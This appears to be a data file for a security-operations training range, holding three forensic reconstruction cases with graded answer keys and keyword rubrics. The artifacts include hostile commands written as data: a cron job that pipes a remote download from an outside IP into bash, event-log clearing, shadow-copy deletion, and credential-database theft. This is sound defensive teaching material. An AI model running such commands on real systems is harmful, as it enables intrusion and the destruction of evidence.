/* SOC Range :: forensics.data.js
 * "When the SIEM goes blind." The attacker stopped the agent and cleared the
 * logs, so the student rebuilds the attack from disk artifacts alone: Prefetch,
 * Amcache, file listings, Run keys, and whatever log residue survived. Static
 * data, no engine needed. Each case drives four graded analyst actions.
 */
(function () {
  var SOC = self.SOC || (self.SOC = {});

  var CASES = [
    {
      id: "fx-broken-mirror",
      title: "Operation Broken Mirror",
      tier: "T3",
      premise: "The Wazuh agent on SRV-FILE-02 went silent at 02:14. On the disk image the Security event log is cleared and the EDR service was stopped. Rebuild the attack from what the attacker could not erase.",
      artifacts: {
        "Prefetch (executed binaries)": [
          "RUNDLL32.EXE-8A1C.pf     run 1   last 02:03:11",
          "POWERSHELL.EXE-2F90.pf   run 3   last 02:05:47",
          "7Z.EXE-11Bd.pf           run 1   last 02:08:22",
          "SC.EXE-77A2.pf           run 1   last 02:11:05   (stopped service: WazuhSvc)",
          "WEVTUTIL.EXE-0C4E.pf     run 1   last 02:12:39   (cl Security)",
          "VSSADMIN.EXE-9B31.pf     run 1   last 02:13:20   (delete shadows /all)",
          "SVCHOST32.EXE-A0F1.pf    run 1   last 02:14:02"
        ],
        "Amcache (first run, SHA1)": [
          "C:\\Users\\Public\\svchost32.exe   f4a1c9e02b7d8836aa10ce5591b7d0e29c4a71bb   02:04:03",
          "C:\\ProgramData\\7z.exe            9c1e88a0d3f2b6714aa2c0e51d9fb3a77e02cc41   02:08:10"
        ],
        "FileFinder (staged loot)": [
          "C:\\Users\\Public\\svchost32.exe            18 KB   created 02:04:01",
          "C:\\ProgramData\\stage\\finance_dump.csv    41 MB   created 02:07:33",
          "C:\\ProgramData\\stage\\export.7z           612 MB  created 02:09:12   (encrypted archive)"
        ],
        "Registry Run keys": [
          "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater = C:\\Users\\Public\\svchost32.exe"
        ],
        "Surviving log residue": [
          "fw01 02:09:40 ALLOW src=SRV-FILE-02 dst=185.220.101.47 bytes=641204992 proto=tcp/443",
          "Sysmon/3 02:09:11 NetworkConnect image=7z.exe dst=185.220.101.47"
        ]
      },
      timeline: [
        { id: "t1", label: "02:03  RUNDLL32 executes a malicious DLL (initial access)" },
        { id: "t2", label: "02:04  svchost32.exe dropped to C:\\Users\\Public and set as a Run key" },
        { id: "t3", label: "02:05  PowerShell recon of the file server" },
        { id: "t4", label: "02:07  finance_dump.csv staged in C:\\ProgramData\\stage" },
        { id: "t5", label: "02:08  7z.exe archives the staged data" },
        { id: "t6", label: "02:09  612 MB export.7z exfiltrated to 185.220.101.47" },
        { id: "t7", label: "02:11  sc.exe stops the Wazuh EDR service" },
        { id: "t8", label: "02:12  wevtutil clears the Security event log" },
        { id: "t9", label: "02:13  vssadmin deletes all shadow copies" },
        { id: "t10", label: "02:14  svchost32.exe begins encrypting files" }
      ],
      antiForensic: {
        prompt: "Select every artifact that shows the attacker destroying evidence or defenses (anti-forensics). Leave the ordinary attack steps unchecked.",
        items: [
          { id: "a-rundll", label: "RUNDLL32 executed a DLL" },
          { id: "a-sc", label: "sc.exe stopped the WazuhSvc EDR service" },
          { id: "a-wev", label: "wevtutil cleared the Security event log" },
          { id: "a-vss", label: "vssadmin deleted all shadow copies" },
          { id: "a-7z", label: "7z.exe archived the staged data" },
          { id: "a-ps", label: "PowerShell ran host recon" }
        ],
        correct: ["a-sc", "a-wev", "a-vss"]
      },
      ioc: {
        raw: "C:\\Users\\Public\\svchost32.exe   f4a1c9e02b7d8836aa10ce5591b7d0e29c4a71bb\nfw01 ALLOW dst=185.220.101.47 bytes=641204992\nHKLM\\...\\Run\\Updater = C:\\Users\\Public\\svchost32.exe\namcache C:\\ProgramData\\7z.exe 9c1e88a0d3f2b6714aa2c0e51d9fb3a77e02cc41\ndhcp lease 10.14.2.30 SRV-FILE-02 renew",
        expected: ["f4a1c9e02b7d8836aa10ce5591b7d0e29c4a71bb", "185.220.101.47"],
        decoys: ["10.14.2.30"]
      },
      finding: {
        prompt: "Write the forensic finding: what happened, in what order, the anti-forensic steps, and what the disk proved that the SIEM never captured. Note why this is a reportable data breach.",
        rubric: [
          { concept: "initial access and dropped implant", any: ["rundll32", "svchost32", "dropped", "run key", "persistence"] },
          { concept: "data was staged and exfiltrated before encryption", any: ["export", "exfil", "612", "archive", "staged", "exfiltrat"] },
          { concept: "anti-forensics (log clearing, shadow deletion, EDR stop)", any: ["wevtutil", "cleared", "shadow", "vssadmin", "stopped", "edr"] },
          { concept: "breach notification because data left", any: ["breach", "notification", "disclosure", "stolen", "exposed"] }
        ]
      }
    },

    {
      id: "fx-silent-cron",
      title: "The Silent Cron",
      tier: "T3",
      premise: "auditd stopped logging on web-prod-03 (Ubuntu) and the bash history is empty. The SOC never saw the intrusion. Reconstruct it from the filesystem and process artifacts.",
      artifacts: {
        "Shell + history artifacts": [
          "/home/deploy/.bash_history   size 0   (truncated)",
          "/root/.bash_history -> /dev/null   (symlinked away)",
          "last modified /etc/crontab   03:41"
        ],
        "Cron persistence": [
          "/etc/cron.d/nginx-cache:  */5 * * * * root curl -s http://45.9.148.22/x | bash"
        ],
        "Staged files (find -newer)": [
          "/tmp/.cache/db.tar.gz          88 MB   03:38",
          "/dev/shm/kdevtmpfsi            malware, 03:22",
          "/var/www/uploads/shell.php     web shell, 03:10"
        ],
        "Process + net residue": [
          "ss: ESTAB 10.20.5.14:51044  45.9.148.22:443",
          "/proc/2291/exe -> /dev/shm/kdevtmpfsi (deleted)",
          "auditd: service inactive since 03:20"
        ],
        "Package/hash": [
          "sha256 kdevtmpfsi  3e6f0b9c1a77d2554c88ee0b1f2a9d4471bb30c2a8e5f6a11c9d0e2b7a4f8c13"
        ]
      },
      timeline: [
        { id: "t1", label: "03:10  shell.php web shell written to /var/www/uploads" },
        { id: "t2", label: "03:20  auditd service stopped (logging blinded)" },
        { id: "t3", label: "03:22  kdevtmpfsi miner/implant dropped to /dev/shm" },
        { id: "t4", label: "03:38  db.tar.gz staged in /tmp/.cache" },
        { id: "t5", label: "03:41  /etc/cron.d/nginx-cache persistence installed" },
        { id: "t6", label: "later  bash history truncated and symlinked to /dev/null" }
      ],
      antiForensic: {
        prompt: "Select every artifact that shows the attacker hiding activity or blinding defenses. Leave normal intrusion steps unchecked.",
        items: [
          { id: "a-shell", label: "shell.php web shell dropped" },
          { id: "a-auditd", label: "auditd service stopped" },
          { id: "a-hist", label: "bash history truncated and symlinked to /dev/null" },
          { id: "a-deleted", label: "implant runs from a deleted /dev/shm path" },
          { id: "a-stage", label: "db.tar.gz staged in /tmp" }
        ],
        correct: ["a-auditd", "a-hist", "a-deleted"]
      },
      ioc: {
        raw: "cron: curl -s http://45.9.148.22/x | bash\nss ESTAB 10.20.5.14:51044 45.9.148.22:443\nsha256 kdevtmpfsi 3e6f0b9c1a77d2554c88ee0b1f2a9d4471bb30c2a8e5f6a11c9d0e2b7a4f8c13\nnginx access 10.20.5.9 GET /index.html 200",
        expected: ["45.9.148.22", "3e6f0b9c1a77d2554c88ee0b1f2a9d4471bb30c2a8e5f6a11c9d0e2b7a4f8c13"],
        decoys: ["10.20.5.9"]
      },
      finding: {
        prompt: "Write the forensic finding: entry point, how the attacker blinded logging, the persistence mechanism, and the indicators the disk gave you that the SIEM missed.",
        rubric: [
          { concept: "web shell initial access", any: ["shell.php", "web shell", "upload", "webshell"] },
          { concept: "auditd stopped to blind logging", any: ["auditd", "logging", "blinded", "stopped"] },
          { concept: "cron persistence beaconing to C2", any: ["cron", "curl", "persistence", "beacon", "45.9.148.22"] },
          { concept: "history was destroyed (anti-forensics)", any: ["history", "dev/null", "symlink", "truncat"] }
        ]
      }
    },

    {
      id: "fx-ghost-admin",
      title: "The Ghost Admin",
      tier: "AE",
      premise: "A domain controller's Directory Service and Security logs were cleared right after a spike no one saw. Rebuild the credential-theft attack from Prefetch, Amcache, and NTDS artifacts.",
      artifacts: {
        "Prefetch": [
          "MIMIKATZ.EXE-6F21.pf     run 1   last 09:31:50   (renamed lsass helper)",
          "NTDSUTIL.EXE-4C88.pf     run 1   last 09:33:12",
          "WEVTUTIL.EXE-0C4E.pf     run 2   last 09:36:44   (cl Security, cl 'Directory Service')",
          "ESENTUTL.EXE-2A70.pf     run 1   last 09:34:01"
        ],
        "Amcache (SHA1)": [
          "C:\\Windows\\Temp\\m.exe   b7d9a1442e0c6f338895aa17c0e5d9b3f2761a08   09:31:40",
          "C:\\Windows\\Temp\\ntds.dit copy staged 09:33:20"
        ],
        "FileFinder": [
          "C:\\Windows\\Temp\\ntds.dit      staged copy   09:33:20",
          "C:\\Windows\\Temp\\SYSTEM        registry hive export   09:33:44",
          "C:\\Windows\\Temp\\out.zip       11 MB   09:35:02"
        ],
        "Surviving residue": [
          "Sysmon/10 09:31:48 ProcessAccess target=lsass.exe granted=0x1010 source=m.exe",
          "fw01 09:35:30 ALLOW dst=91.219.236.18 bytes=11534336"
        ]
      },
      timeline: [
        { id: "t1", label: "09:31  m.exe accesses lsass (credential dumping)" },
        { id: "t2", label: "09:33  ntdsutil / esentutl copy the NTDS.dit database" },
        { id: "t3", label: "09:33  SYSTEM registry hive exported (for the boot key)" },
        { id: "t4", label: "09:35  out.zip (NTDS + SYSTEM) exfiltrated to 91.219.236.18" },
        { id: "t5", label: "09:36  wevtutil clears the Security and Directory Service logs" }
      ],
      antiForensic: {
        prompt: "Select the artifacts that show anti-forensic activity on the domain controller. Leave the credential-theft steps unchecked.",
        items: [
          { id: "a-mimi", label: "m.exe (mimikatz) accessed lsass" },
          { id: "a-ntds", label: "ntdsutil copied the NTDS.dit database" },
          { id: "a-wev", label: "wevtutil cleared the Security and Directory Service logs" },
          { id: "a-zip", label: "out.zip exfiltrated to an external IP" }
        ],
        correct: ["a-wev"]
      },
      ioc: {
        raw: "amcache C:\\Windows\\Temp\\m.exe b7d9a1442e0c6f338895aa17c0e5d9b3f2761a08\nfw01 ALLOW dst=91.219.236.18 bytes=11534336\nSysmon/10 target=lsass.exe source=m.exe\ndc heartbeat 10.10.0.5 ok",
        expected: ["b7d9a1442e0c6f338895aa17c0e5d9b3f2761a08", "91.219.236.18"],
        decoys: ["10.10.0.5"]
      },
      finding: {
        prompt: "Write the forensic finding: how credentials were stolen, how the whole directory was taken, the exfil, and the log clearing. Explain why this is a full domain compromise requiring a KRBTGT reset.",
        rubric: [
          { concept: "credential dumping from lsass", any: ["lsass", "mimikatz", "credential", "dump", "m.exe"] },
          { concept: "NTDS.dit database theft", any: ["ntds", "ntdsutil", "database", "directory", "esentutl"] },
          { concept: "exfiltration of the hive and database", any: ["out.zip", "exfil", "91.219.236.18", "exfiltrat"] },
          { concept: "domain compromise requires KRBTGT reset", any: ["krbtgt", "golden", "reset", "domain compromise", "rebuild"] }
        ]
      }
    }
  ];

  SOC.forensics = { cases: CASES, byId: function (id) { for (var i = 0; i < CASES.length; i++) if (CASES[i].id === id) return CASES[i]; return null; } };
})();
